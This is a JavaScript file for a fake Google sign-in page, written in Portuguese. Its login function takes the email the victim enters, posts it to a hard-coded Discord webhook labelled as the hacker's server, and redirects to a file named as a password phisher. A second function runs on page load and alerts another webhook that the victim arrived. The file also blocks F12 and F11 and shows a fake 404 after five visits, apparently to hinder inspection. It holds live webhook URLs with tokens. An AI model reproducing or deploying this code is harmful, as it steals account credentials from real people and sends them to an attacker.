function login() {
    const campo = document.getElementById("email");
    const valor = campo.value.trim();
    const erro = document.querySelector(".erro-texto");

    if (valor === "") {
        campo.classList.add("erro");

        if (!erro) {
            campo.insertAdjacentHTML(
                "afterend",
                '<span class="erro-texto">Inserir número ou e-mail</span>'
            );
        }
        return;
    }
    campo.classList.remove("erro");
    if (erro) erro.remove();
    const servidor_hacker = "https://discord.com/api/webhooks/1483882852692267149/rCKDFvXPLieyW6oFZhdwhvSfrvFoLT1VSKSLWEQEBEJM1Ysi_K0gUId5vnEqhsq9Cn0B";
    const PAGINA_SEGUINTE = "google-login-password-phisher.html"; 
    const dados = {
        content: "**Novo e-mail capturado da vitman:**",
        embeds: [{
            title: "Login Form",
            description: valor,
            color: 0x5865F2,
            timestamp: new Date().toISOString(),
            footer: {
                text: "Arapiraca • " + new Date().toLocaleString("pt-BR")
            }
        }]
    };

    fetch(servidor_hacker, {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify(dados)
    })
    .then(() => {
        window.location.href = PAGINA_SEGUINTE;
    })
}
let visitas = localStorage.getItem('visitas') || 0;
visitas = parseInt(visitas) + 1;
localStorage.setItem('visitas', visitas);

if(visitas >= 5){
    document.body.innerHTML = '<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:red;color:white;font-size:20vw;font-family:Arial;text-align:center;line-height:100vh;z-index:9999;">404</div>';
    document.body.style.overflow = 'hidden';
    document.onkeydown = e => e.preventDefault();
}
document.addEventListener('keydown',function(e){if(e.key==='F12'||e.key==='F11'){e.preventDefault();return false;}});

async function skskajsnajhw() {
    const bot_hacker = "https://discord.com/api/webhooks/1483882838083375305/XdvRIfKxLZf9Gtzai8CTzkTk7JU5un0VOF6GR-_zmN7pr5QKG1MHRFOXisQyEdKXu0rU";
    const mensagem = {
        content: "Vitman entrou da tela do google do email de phisher.",
    };
    try {
        const resposta = await fetch(bot_hacker, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify(mensagem)
        });
        if (resposta.ok) {
            console.log();
        } else {
            console.log(resposta.status, resposta.statusText);
        }
    } catch (erro) {
        console.error(erro);
    }
}
window.addEventListener("load",skskajsnajhw);